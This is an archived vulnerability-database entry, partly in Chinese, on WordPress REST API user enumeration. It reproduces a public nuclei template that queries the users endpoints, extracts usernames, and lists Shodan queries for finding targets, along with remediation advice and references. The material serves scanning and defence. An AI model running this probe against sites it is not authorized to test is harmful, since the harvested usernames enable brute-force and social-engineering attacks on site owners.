---
title: 'wp-user-enum: WordPress REST API User Enumeration'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-user-enum.yaml
biupoc_url: https://poc.biu.life/ti/dd-MBMRQv1-uyZ8DtevKYX-7824PD8IwdmNL1_Uv6alBNPjyhCmWfQTjipS-zxbZ1LijVRjsblRdkZ7BELqYxff8vpmsKA
references:
- https://github.com/saadibabar/wp-user-enum
- https://medium.com/@gasmask/user-enumeration-via-wordpress-rest-api-a-security-testing-walkthrough-17a6517d3934
- https://gosecure.ai/blog/2021/03/16/6-ways-to-enumerate-wordpress-users/
- https://www.acunetix.com/vulnerabilities/web/wordpress-rest-api-user-enumeration/
- https://github.com/K3ysTr0K3R/CVE-2017-5487-EXPLOIT
- https://blog.sucuri.net/2024/07/wordpress-user-enumeration.html
- https://hackertarget.com/wordpress-user-enumeration/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-rest-api-user-enumeration
- https://portalzine.de/stop-snoops-dead-in-their-tracks-the-real-deal-on-wordpress-user-enumeration/
- https://threatprotect.qualys.com/2017/03/08/wordpress-rest-api-user-enumeration-abuse/
- https://www.tenable.com/plugins/was/98203
---

# wp-user-enum: WordPress REST API User Enumeration

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dd-MBMRQv1-uyZ8DtevKYX-7824PD8IwdmNL1_Uv6alBNPjyhCmWfQTjipS-zxbZ1LijVRjsblRdkZ7BELqYxff8vpmsKA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The REST API exposed user data for all users who had authored a post of a public post type. WordPress 4.7.1 limits this to only post types which have specified that they should be shown within the REST API.

## PoC

```yaml
id: wp-user-enum

info:
  name: WordPress REST API User Enumeration
  author: Manas_Harsh,daffainfo,geeknik,dr0pd34d
  severity: low
  description: |
    The REST API exposed user data for all users who had authored a post of a public post type. WordPress 4.7.1 limits this to only post types which have specified that they should be shown within the REST API.
  impact: |
    An attacker can easily determine valid usernames, which can lead to targeted attacks such as brute force attacks or social engineering.
  remediation: |
    Install a WordPress plugin such as Stop User Enumeration. Stop User Enumeration is a security plugin designed to detect and prevent hackers scanning your site for user names.
  reference:
    - https://www.acunetix.com/vulnerabilities/web/wordpress-rest-api-user-enumeration/
    - https://wordpress.org/plugins/stop-user-enumeration/
    - https://www.afteractive.com/wordpress-user-enumeration-vulnerability/
  classification:
    cpe: cpe:2.3:a:wordpress:wordpress:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    vendor: wordpress
    product: wordpress
    shodan-query:
      - http.component:"WordPress"
      - http.component:"wordpress"
      - cpe:"cpe:2.3:a:wordpress:wordpress"
  tags: cve2017,cve,wordpress,wp,edb,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-json/wp/v2/users/"
      - "{{BaseURL}}/?rest_route=/wp/v2/users/"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"id":'
          - '"name":'
          - '"slug":'
        condition: and

      - type: word
        part: header
        words:
          - "application/json"

      - type: status
        status:
          - 200

    extractors:
      - type: json
        name: "usernames"
        json:
          - '.[] | .slug'
          - '.[].name'
        part: body
# digest: 4a0a0047304502203d2fe66d48262a3c6ce29d12bc9dc6503b051b5628726b610b4c4676d786e094022100d4eb296c423c2dcdeb7951dc149c42dc866ecc873b1ff4986ab3be8fbc0be2ed:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-user-enum-wordpress-rest-api-user-enumeration.yaml`](../../pocs/2025/2025_wp-user-enum-wordpress-rest-api-user-enumeration.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-user-enum.yaml
- https://github.com/saadibabar/wp-user-enum
- https://medium.com/@gasmask/user-enumeration-via-wordpress-rest-api-a-security-testing-walkthrough-17a6517d3934
- https://gosecure.ai/blog/2021/03/16/6-ways-to-enumerate-wordpress-users/
- https://www.acunetix.com/vulnerabilities/web/wordpress-rest-api-user-enumeration/
- https://github.com/K3ysTr0K3R/CVE-2017-5487-EXPLOIT
- https://blog.sucuri.net/2024/07/wordpress-user-enumeration.html
- https://hackertarget.com/wordpress-user-enumeration/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-rest-api-user-enumeration
- https://portalzine.de/stop-snoops-dead-in-their-tracks-the-real-deal-on-wordpress-user-enumeration/
- https://threatprotect.qualys.com/2017/03/08/wordpress-rest-api-user-enumeration-abuse/
- https://www.tenable.com/plugins/was/98203
